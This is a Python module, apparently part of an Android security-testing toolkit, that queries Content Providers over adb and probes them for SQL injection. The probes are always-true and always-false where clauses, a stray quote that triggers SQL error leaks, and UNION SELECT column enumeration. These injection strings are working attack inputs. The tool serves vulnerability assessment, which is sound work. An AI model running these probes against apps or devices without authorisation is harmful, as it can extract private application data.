# -*- coding: utf-8 -*-
"""Content Provider 实测探针（动态 · 需设备）
================================================

对外接口：
    provider_query(uri, projection=None, where=None, sort_order=None)
        -> 机械执行设备端 `content query --uri ...` 并解析 Row 行
    provider_injection_test(uri)
        -> 三步注入探测：基线 / 恒真 vs 恒假行数对比 / 引号报错 SQL 泄露
           + UNION 列数枚举（1..8），全部以【真实响应】为证据，不猜测

边界：只下发查询并原样带回响应；"疑似注入"的判定规则机械透明，最终结论由上层/人工确认。
"""

from secdroid.core import adb
from secdroid.core.result import SecResult, fail, ok, wrap_call


def _run_content(args) -> tuple:
    cmd = f"content query {args}"
    return adb.shell(cmd, timeout=30)


def _shq(v):
    """对 content query 的 --where/--projection/--sort 值做 shell 安全引号：
    已带单/双引号则原样；含空白则整体用双引号包裹（转义内部双引号）。
    避免 adb shell 把空格二次切分导致静默错结果。"""
    v = str(v)
    if not v:
        return v
    if (v[0] == '"' and v[-1] == '"') or (v[0] == "'" and v[-1] == "'"):
        return v  # 调用方已自带引号，跳过（防双引号）
    if " " in v or "\t" in v:
        return '"{}"'.format(v.replace('"', '\\"'))
    return v


def _parse_rows(out: str):
    """content query 输出形如 'Row: 0 key=value, key2=value2'，机械解析成 dict 列表。"""
    rows = []
    for line in (out or "").splitlines():
        line = line.strip()
        if not line.startswith("Row:"):
            continue
        fields = {}
        body = line[len("Row:"):].lstrip("0123456789 ").lstrip()
        for pair in body.split(", "):
            if "=" in pair:
                k, v = pair.split("=", 1)
                fields[k.strip()] = v.strip()
        rows.append(fields)
    return rows


def provider_query(uri: str, projection: str | None = None, where: str | None = None,
                   sort_order: str | None = None) -> SecResult:
    return wrap_call(_provider_query, uri, projection, where, sort_order)


def _provider_query(uri, projection, where, sort_order) -> SecResult:
    uri = str(uri or "").strip()
    if not uri.startswith("content://"):
        return fail(f"uri 必须以 content:// 开头: {uri}")
    args = f"--uri {_shq(uri)}"
    if projection:
        args += f" --projection {_shq(projection)}"
    if where:
        args += f" --where {_shq(where)}"
    if sort_order:
        args += f" --sort {_shq(sort_order)}"
    # 本层自动对含空白的值做 shell 引号；调用方仍可自带引号（被识别为已包裹而跳过）
    code, out, err = _run_content(args)
    output = (out + ("\n" + err if err.strip() else "")).strip()
    rows = _parse_rows(out)
    if code != 0 and not rows:
        return fail(f"content query 失败(code={code}): {output[:300]}",
                    data={"uri": uri, "args": args})
    return ok({"uri": uri, "args": args, "count": len(rows), "rows": rows,
               "raw": output[:2000]})


def provider_injection_test(uri: str) -> SecResult:
    return wrap_call(_provider_injection_test, uri)


def _q(uri, where=None):
    args = f"--uri {uri}"
    if where is not None:
        args += f" --where {where}"
    code, out, err = _run_content(args)
    raw = (out + err).strip()
    # Android 15 的 content CLI：空结果打印 "No result found" 且退出时常段错误(rc!=0)
    # —— 空结果是正常语义，不算失败
    if "no result found" in raw.lower():
        code, raw = 0, ""
    return code, _parse_rows(out), raw


def _provider_injection_test(uri) -> SecResult:
    uri = str(uri or "").strip()
    if not uri.startswith("content://"):
        return fail(f"uri 必须以 content:// 开头: {uri}")

    steps = {}

    # 1) 基线（无 where）
    code, rows, raw = _q(uri)
    steps["baseline"] = {"count": len(rows), "error": raw[:200] if code != 0 and not rows else ""}
    if code != 0 and not rows:
        return ok({"uri": uri, "suspected": False,
                   "note": "provider 不可查询或无权限（基线即失败）", "steps": steps})

    # 2) 恒真 vs 恒假：行数随 where 语义变化 => selection 被真实拼接执行
    code_t, rows_t, err_t = _q(uri, "'1=1'")
    code_f, rows_f, err_f = _q(uri, "'1=2'")
    steps["tautology_1_1"] = {"count": len(rows_t), "error": err_t[:200] if code_t != 0 and not rows_t else ""}
    steps["contradiction_1_2"] = {"count": len(rows_f), "error": err_f[:200] if code_f != 0 and not rows_f else ""}
    executed = (len(rows_t) == len(rows) and len(rows_f) == 0
                and not steps["tautology_1_1"]["error"] and not steps["contradiction_1_2"]["error"])

    # 3) 引号报错：畸形 selection 是否回显 SQL 片段
    code_e, _rows_e, raw_e = _q(uri, "'")
    sql_leak = ""
    for kw in ("syntax error", "sqlite", "SQLiteException", "unrecognized token"):
        if kw.lower() in raw_e.lower():
            sql_leak = raw_e[:300]
            break
    steps["quote_error"] = {"sql_leak": sql_leak}

    # 4) UNION 列数枚举（1..8）：命中即证明可带出自定义列
    union_hit = None
    for n in range(1, 9):
        # selection 直接拼进 WHERE（无括号包裹），模板不带右括号
        union = "'1=2 UNION SELECT {}--".format(",".join(str(i) for i in range(1, n + 1)))
        code_u, rows_u, _e = _q(uri, union)
        if code_u == 0 and rows_u:
            union_hit = {"columns": n, "sample_rows": rows_u[:3]}
            break
    steps["union_probe"] = union_hit or {"columns": None}

    suspected = executed or bool(sql_leak) or bool(union_hit)
    evidences = []
    if executed:
        evidences.append(f"恒真/恒假行数随 selection 语义变化（{len(rows)} vs 0）")
    if sql_leak:
        evidences.append(f"畸形 selection 回显 SQL 错误: {sql_leak[:120]}")
    if union_hit:
        evidences.append("UNION SELECT {} 列探测命中".format(union_hit["columns"]))
    return ok({
        "uri": uri,
        "suspected": suspected,
        "evidence": evidences,
        "steps": steps,
        "note": "判定规则机械透明（行数语义/报错回显/UNION 枚举），最终结论由上层确认",
    })
